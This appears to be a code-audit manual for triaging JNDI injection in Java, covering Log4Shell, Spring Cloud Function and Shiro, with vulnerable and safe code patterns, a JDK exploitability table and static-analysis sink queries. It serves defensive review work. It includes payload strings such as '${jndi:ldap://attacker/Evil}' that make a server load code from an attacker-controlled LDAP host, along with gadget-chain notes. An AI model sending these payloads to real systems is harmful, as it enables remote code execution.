# JNDI Injection — Judgment Manual

## Trigger
Code uses `InitialContext.lookup()` / `Context.lookup()` with user-controllable URL. OR component CVE scan finds Log4j2 < 2.15.0 (Log4Shell), Spring Cloud Function (CVE-2022-22963), or Shiro < 1.2.5 (SHIRO-550).

**JNDI injection ≠ RCE always.** JDK version, trustURLCodebase, and available protocol handlers determine exploitability.

## Confirmation Checklist

1. **Is the JNDI lookup URL user-controllable?** — `ctx.lookup(request.getParameter("jndiName"))` = direct injection. `ctx.lookup("java:comp/env/" + userInput)` = partial.
2. **Which protocol?** — `ldap://` (most exploitable), `rmi://` (JDK < 8u121), `dns://` (data exfiltration only), `java:` (local only, safe).
3. **JDK version?** — `< 8u191` / `< 11.0.1`: `trustURLCodebase=true` by default → remote class loading works. `>= 8u191`: needs local gadget chain (e.g., Tomcat ElProcessor, Groovy).
4. **Is the JNDI feature actually used?** — Many apps import `javax.naming` for local `java:comp/env` lookups (safe). Flag only if the lookup URL is from external input.

## Code Pattern Recognition

### Vulnerable
```java
// Direct user-controlled lookup
ctx.lookup(request.getParameter("jndiUrl"));
// Payload: ldap://attacker.com/Evil → remote class loading

// Lookup with concatenation
ctx.lookup("ldap://" + host + "/" + name);

// Log4Shell vector (Log4j 2.x < 2.15.0)
logger.info("Request: " + userAgent);  // ${jndi:ldap://attacker/Evil} in User-Agent
```

### Safe / False Positive
```java
// java: protocol — local JNDI only, no remote risk
ctx.lookup("java:comp/env/jdbc/mydb");  // SAFE

// Hardcoded name
ctx.lookup("myApp/MyBean");  // SAFE (no external URL)

// InitialContext with no lookup
new InitialContext();  // SAFE (just creates context)
```

## JDK Version → Exploitability

| JDK Version | `trustURLCodeBase` | RMI | LDAP | Notes |
|-------------|---------------------|-----|------|-------|
| < 8u121 | true | RCE | RCE | Both work |
| 8u121 - 8u191 | true | Blocked | RCE | LDAP still works |
| >= 8u191 | false | Blocked | Need gadget | ElProcessor/Tomcat |
| >= 17 | false | Blocked | Need gadget | Harder, but possible |

## Attack Chains

### Direct RCE (JDK < 8u191)
```
ctx.lookup("ldap://attacker/Evil") → LDAP server returns Reference → class loading → RCE
```

### With Gadget (JDK >= 8u191)
```
ctx.lookup("ldap://attacker/Evil") → LDAP returns Serialized object → 
  → local gadget chain (ElProcessor/CommonsCollections) → RCE
```

### Log4Shell Chain
```
User-Agent: ${jndi:ldap://attacker/Evil} → Log4j2 interpolates → JNDI lookup → RCE
```

### Shiro RememberMe Chain
```
Cookie: rememberMe=<encrypted-gadget> → Shiro decrypts → deserializes → RCE (not JNDI directly, but related)
```

## Sinks to add to queries/sinks.sc

```scala
val jndiSinks = cpg.call.methodFullName("javax.naming.InitialContext.lookup:.*")
  .map(c => SinkInfo("jndi-injection", c.code.take(200), ...)).l ++
  cpg.call.methodFullName("javax.naming.Context.lookup:.*")
  .map(c => SinkInfo("jndi-injection", c.code.take(200), ...)).l
```

## Exploitability Assessment

| Factor | High | Medium | Low |
|--------|------|--------|-----|
| URL source | HTTP param | Cookie/Header | Config file only |
| Protocol | ldap:// controllable | rmi:// (old JDK) | java: only |
| JDK version | < 8u191 | 8u191-17 + gadget | > 17 + no gadget |
| Auth | No auth | User login | Admin |

## Common False Positives

- `InitialContext` without `.lookup()` — just context creation, not injection
- `java:comp/env/` prefix hardcoded — only local namespace lookup
- Spring's `JndiTemplate.lookup()` with fixed name — verify if the name is config-injected
